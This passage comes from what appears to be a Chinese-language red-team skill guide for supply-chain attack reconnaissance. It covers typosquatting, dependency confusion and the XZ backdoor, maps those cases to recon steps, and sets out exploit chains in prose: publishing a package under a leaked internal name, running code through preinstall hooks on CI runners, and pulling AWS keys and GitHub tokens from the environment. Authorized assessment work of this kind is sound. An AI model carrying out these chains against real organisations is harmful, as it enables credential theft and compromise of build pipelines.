  - Semgrep: https://semgrep.dev/blog/2025/popular-github-action-tj-actionschanged-files-is-compromised/
- **侦察要点：** 这是当前产出最高的侦察向量。在公开仓库中 grep `uses: <org>/<repo>@v\d+`（可变标签）对比 `uses: <org>/<repo>@<sha>`（已固定）。任何未固定的第三方 action = 供应链风险。本技能的第 6 步应明确标记可变标签的使用。

### 10. PyPI 仿冒拼写（`colourama`、`python3-dateutil`、`jeIlyfish` 等）

- **流程：** 攻击者注册名称在视觉/排版上与热门包相似的 PyPI 包 —— `colourama` 对应 `colorama`、`python3-dateutil` 对应 `python-dateutil`、`jeIlyfish`（用大写 I 代替 L）对应 `jellyfish`。每个都包含 `setup.py` 安装后钩子，外泄 SSH 密钥、GPG 密钥、GitHub token，或安装针对 `~/.bitcoin/wallet.dat` 的加密货币窃取器。
- **根本原因：** PyPI 允许视觉上易混淆的名称；pip 按精确字符串匹配解析名称。新包发布没有人脸审查闸门。
- **影响：** 每次活动在被下架前通常 <10K 次安装，但 `jeIlyfish` 存活了 1 年（2018 年 12 月 → 2019 年 12 月）。累计：Snyk/Phylum/Sonatype/ReversingLabs 每年记录数十次活动。
- **参考：**
  - ReversingLabs jeIlyfish/python3-dateutil: https://www.reversinglabs.com/blog/mining-for-malicious-ruby-gems
  - Snyk colourama / pytagora 分析: https://snyk.io/blog/malicious-packages-found-to-be-typo-squatting-in-pypi/
  - Phylum 2024 仿冒拼写报告: https://blog.phylum.io/the-state-of-the-software-supply-chain/
  - Sonatype 2024 软件供应链现状（发现 >700K 个恶意包）: https://www.sonatype.com/state-of-the-software-supply-chain/
- **侦察要点：** 本技能第 5 步（仿冒拼写候选生成）直接对应这里。对于外部侦察，你只是列出候选仿冒拼写名称 —— 除非获得明确授权，绝不要发布。交付成果是“你的热门依赖的这 17 个仿冒拼写变体目前未被占用；建议：防御性地注册它们。”

### 11. Alex Birsan 依赖混淆披露（2021 年 2 月）

- **流程：** Birsan 从泄露的 `package.json` 文件（公开缓存在 archive.org、意外公开的 GitHub 仓库、JS bundle）中提取了 Apple、微软、PayPal、Shopify、Uber、Tesla、Yelp 以及约 35 家其他公司的内部 npm scope 名称。他在公开 npm/PyPI/RubyGems 上发布了使用这些内部名称且 semver 更高的包。大多数公司的构建系统随后解析公开包而非内部包，并执行了他仅含遥测的 payload。
- **根本原因：** 包管理器（npm、pip、gem）默认“最高版本胜出，无论仓库”。内部包名泄露到外部来源。没有 scope 到仓库的强制约束。
- **影响：** 获得 $130K+ 漏洞赏金（2021 年跨多个项目已知单名研究人员最高奖金）；催生了整个“依赖混淆”攻击类别；npm/PyPI/Microsoft Azure Artifacts 都发布了缓解措施。
- **参考：**
  - Birsan 原始文章: https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610
  - 微软白皮书: https://azure.microsoft.com/en-us/resources/3-ways-to-mitigate-risk-using-private-package-feeds/
  - GitHub 事后分析（npm 侧）: https://github.blog/2021-02-12-how-to-prevent-dependency-confusion-on-public-package-registries/
  - Snyk 研究: https://snyk.io/blog/dependency-confusion-vulnerability-novel-supply-chain-attack/
- **侦察要点：** 这是本技能第 3 步 + 第 4 步的奠基性引用。通过 JS bundle 发现内部 scope 是典型的侦察路径。注意 Birsan 的严重性校准：对大多数目标而言，“名称未被占用”本身就足够了，因为它们的构建使用的 `npm install` 所依赖的配置会回退到公开 npm —— 但本技能的严重性表正确地指出这并非普遍成立。

### 12. XZ Utils（CVE-2024-3094，2024 年 3 月）

- **流程：** “Jia Tan”（`JiaT75`）在 2 年多时间里对 `xz-utils`（几乎每个 Linux 发行版都使用的上游 OSS 压缩库）的维护者进行了社会工程。在获得共同维护者身份后，他们在 `liblzma` 构建过程中插入了一个多阶段后门 —— 伪装成测试夹具 —— 该后门会通过 OpenSSH 的 systemd-notify 集成劫持 SSH 认证。
- **根本原因：** 单一维护者 OSS 倦怠 + 国家级耐心（Operation J / 疑似 APT）。后门在主要发行版分发之前就被捕获（只有 Fedora Rawhide 和 Debian unstable 短暂存在过），因为 Andres Freund 在一次基准测试中注意到 500ms 的 SSH 延迟。
- **影响：** 在大规模部署前被捕获，是一次险情事件。引发了全行业对“单一维护者关键 OSS”风险的重新评估。CISA、NIST、OpenSSF 都发布了事后分析。
- **参考：**
  - CISA 公告: https://www.cisa.gov/news-events/alerts/2024/03/29/reported-supply-chain-compromise-affecting-xz-utils-data-compression-library-cve-2024-3094
  - Andres Freund 的原始披露: https://www.openwall.com/lists/oss-security/2024/03/29/4
  - Russ Cox 时间线: https://research.swtch.com/xz-timeline
  - Sam James 技术拆解: https://gist.github.com/thesamesam/223949d5a074ebc3dce9ee78baad9e27
- **侦察要点：** 这是外部侦察最困难的情况 —— 多年里对维护者进行社会工程留下的外部信号很少。但：GitHub 提交历史分析（新贡献者在关键库上获得提交权限、提交添加混淆的测试夹具、仅在发布时执行的构建变更）正是 Andres Freund 实际所做的。本技能第 2 步（枚举公开仓库）可以扩展为“留意向历史记录很少的账户授予高信任权限”。

---

### 覆盖映射：案例 → 侦察技能步骤

| 技能中的步骤                        | 锚定案例                                        |
| ----------------------------------- | ----------------------------------------------- |
| 第 1 步 — GitHub 组织发现           | Birsan 2021, XZ 2024                            |
| 第 2 步 — 公开仓库制品挖掘          | Codecov 2021, XZ 2024, PHP 2021                 |
| 第 3 步 — 内部包名发现              | Birsan 2021                                     |
| 第 4 步 — 依赖混淆检查              | Birsan 2021, ua-parser-js 2021                  |
| 第 5 步 — 仿冒拼写候选              | PyPI `colourama`/`jeIlyfish`, event-stream 2018 |
| 第 6 步 — GitHub Actions 工作流注入 | tj-actions/changed-files 2025, Codecov 2021     |
| 第 7 步 — Docker/容器仓库挖掘       | Codecov 2021, 3CX 2023                          |
| 第 8 步 — SBOM / 制品元数据         | Log4Shell 2021, MOVEit 2023                     |
| 第 9 步 — 内部仓库 URL 泄露         | Birsan 2021, SolarWinds 2020                    |
| 第 10 步 — npm/PyPI 组织存在情况    | ua-parser-js 2021, event-stream 2018            |

### 全部 12 个案例中的共性模式

- **代码签名救不了你** —— SolarWinds、3CX、ua-parser-js 都分发了合法签名的恶意代码。
- **固定到可变引用是反复出现的失败模式** —— `curl | bash`（Codecov）、`@v35` action 标签（tj-actions）、`^1.0.0` semver（Birsan、event-stream）。
- **对 npm/PyPI 生态系统而言，维护者账户被攻陷 > 技术性 CVE** —— 12 个案例中有 6 个。
- **级联供应链现在已是常态** —— 3CX 来自 X_TRADER；Codecov → HashiCorp → HashiCorp 的下游用户。在概念上假设你目标的供应商的供应商也在范围内。
- **CI runner 是价值最高的立足点** —— 每个攻击者代码在 CI runner 上执行的案例都批量产出了云 / GitHub / 密钥。

---

## 相关技能与利用链

- **`hunt-rce`** —— 依赖混淆最终落脚在安装该包的任何 runner 上的 RCE；CI runner 是价值最高的目标。利用链原语：公开 JS bundle / SBOM / Docker 镜像中泄露的内部包名 → 以同名更高版本向公开 npm/PyPI 发布恶意包 → CI runner 上下一次 `npm install` / `pip install` 在 `preinstall` 钩子中执行攻击者代码 → `hunt-rce` 立足后阶段（环境变量提取可产出 AWS key、GitHub PAT、Slack token）→ 接管 CI 平面。
- **`cloud-iam-deep`** —— CI runner 拥有 IAM 凭据；在那里实现供应链 RCE 就是凭据外泄的盛宴。利用链原语：恶意包在 GitHub Actions runner 上执行 → 从环境读取 `$AWS_ACCESS_KEY_ID` / `$GITHUB_TOKEN` → `cloud-iam-deep` 枚举 → IAM 权限提升链 → 访问生产云平面。
- **`offensive-osint`** —— 侦察纪律高度重叠；SBOM、JS bundle、GitHub 组织枚举、Docker 仓库标签在两者中都存在。利用链原语：`offensive-osint` 的 GitHub 组织侦察产出 CI 工作流中引用的内部包名 → `supply-chain-attack-recon` 将这些名称与公开 npm/PyPI 交叉比对，寻找仿冒拼写/混淆候选。
- **`hunt-cloud-misconfig`** —— 容器仓库（Docker Hub、GHCR、ECR public）经常意外暴露私有镜像。利用链原语：SBOM 挖掘揭示引用了 `internal-tools-v2:latest` → 检查 Docker Hub 是否有意外公开的镜像 → `hunt-cloud-misconfig` 仓库枚举 → 拉取镜像 → 提取烘焙进镜像层的密钥。
- **`triage-validation`** + **`redteam-report-template`** —— 供应链侦察在范围内；实际发布属于外部攻击性（EXTERNAL-OFFENSIVE）且需要明确的书面签字批准。利用链原语：组装仅侦察的候选清单 → 通过 `triage-validation` 的 7-Question Gate（具体是：“我能否在不发布的情况下证明影响？”）→ 通过 `redteam-report-template` 报告为“依赖混淆候选清单 + 复现步骤”，绝不要作为已发布包的 PoC，除非客户已书面签字批准。
